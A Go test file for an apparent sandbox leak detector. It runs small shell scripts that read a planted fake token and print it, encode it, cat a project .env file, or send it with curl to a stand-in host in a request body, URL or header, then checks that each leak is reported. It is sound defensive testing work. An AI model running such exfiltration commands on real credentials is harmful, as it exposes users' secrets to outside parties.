package trial

import (
	"encoding/base64"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

// sampleValue is made up. It has the length of an ordinary access token.
const sampleValue = "sample0value1for2the3matcher4only5"

// TestCredentials runs each script in the real sandbox. The recorder answers the
// web requests, and the test does not contact another computer.
func TestCredentials(t *testing.T) {
	t.Parallel()

	base, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}

	known := filepath.Join(base, "known", "folder", "token")
	writeFile(t, known, sampleValue+"\n")
	writeFile(t, filepath.Join(base, "known", "notes.md"), "ordinary-words-in-notes\n")

	const site = "https://api.example.test"

	read := "v=$(cat '" + known + "')\n"

	for name, test := range map[string]struct {
		script string
		want   string
	}{
		"printed":      {read + "echo \"value: $v\"\n", "printed " + known},
		"error output": {read + "echo \"$v\" >&2\n", "printed " + known},
		"base64":       {read + "printf 'a:%s' \"$v\" | base64\n", "printed " + known},
		"hex":          {read + "printf %s \"$v\" | xxd -p -c 200\n", "printed " + known},
		"project file": {"cat .env\n", "printed PROJECT/.env"},
		"upload": {
			read + "curl -s -d \"a=$v\" " + site + "\n",
			"sent " + known + " to " + site,
		},
		"address": {
			read + "curl -s \"" + site + "/?a=$v\"\n",
			"sent " + known + " to " + site,
		},
		"sign-in": {
			read + "curl -s -H \"X-Sample: $v\" " + site + "\n",
			"used " + known + " for " + site,
		},
		"first part":    {read + "echo \"${v:0:20}\"\n", ""},
		"excluded file": {"echo ordinary-words-in-notes\n", ""},
		"other text":    {"echo sample0value1for2the3matcher4only6\n", ""},
	} {
		t.Run(
			name,
			func(t *testing.T) {
				t.Parallel()
				takeTurn(t)

				project := filepath.Join(base, strings.ReplaceAll(name, " ", "-"))
				script := filepath.Join(project, "run.sh")
				writeFile(t, script, test.script)
				writeFile(t, filepath.Join(project, ".env"), "SAMPLE_VALUE=project7value8only9\n")

				var request Request

				request.Command = "bash " + script
				request.CWD = project
				request.Folders = []string{project}
				request.Scripts = []string{script}
				request.WorkFolder = filepath.Join(base, "work")
				request.Shell = []string{"/bin/bash", "-c"}
				request.Path = "/usr/bin:/bin"
				request.RecordNetwork = true
				request.ReportActions = false
				request.Environment = map[string]string{
					"https_proxy":    "{proxy}",
					"CURL_CA_BUNDLE": "{authority}",
				}
				request.Projects = []string{project}
				request.KnownValues = []CredentialSource{
					{
						Paths:   []string{filepath.Join(base, "known") + "/**"},
						Exclude: []string{"*.md"},
						Pattern: `(\S{12,})`,
					},
					{
						Paths:   []string{"{project}/.env*"},
						Exclude: nil,
						Pattern: `=(\S+)`,
					},
				}
				request.RunTime = 2 * time.Second
				request.MaxBytes = 1 << 20
				request.MaxFiles = 100

				report, err := Run(t.Context(), request)
				if err != nil || report.Incomplete != "" {
					t.Fatalf("report = %+v, error = %v", report, err)
				}

				var found []string

				for _, action := range report.Actions {
					if strings.Contains(action.Target, sampleValue) {
						t.Error("an action contains the value")
					}

					if action.Kind == ActionKnownValue {
						found = append(found, action.Target)
					}
				}

				want := strings.ReplaceAll(test.want, "PROJECT", project)
				if want == "" && len(found) > 0 ||
					want != "" && !slices.Equal(found, []string{want}) {
					t.Errorf("credentials = %q, want %q", found, want)
				}
			},
		)
	}
}

// TestCredentialPositions checks every position of a value in base64 text.
func TestCredentialPositions(t *testing.T) {
	t.Parallel()

	path := filepath.Join(t.TempDir(), "token")
	writeFile(t, path, sampleValue)

	index := readCredentials(
		[]CredentialSource{{Paths: []string{path}, Exclude: nil, Pattern: `(\S+)`}},
		nil,
	)

	for _, before := range []string{"", "a", "ab", "abc"} {
		text := base64.StdEncoding.EncodeToString([]byte(before + sampleValue + "xyz"))
		if got := index.find([]byte("data " + text)); !slices.Equal(got, []string{path}) {
			t.Errorf("find with %d bytes before the value = %q", len(before), got)
		}
	}

	large := []byte(strings.Repeat("ordinary output line\n", maximumOutput/21))
	start := time.Now()

	if got := index.find(large); got != nil {
		t.Errorf("find = %q in ordinary text", got)
	}

	t.Logf("checked %d MB in %s", len(large)>>20, time.Since(start))
}
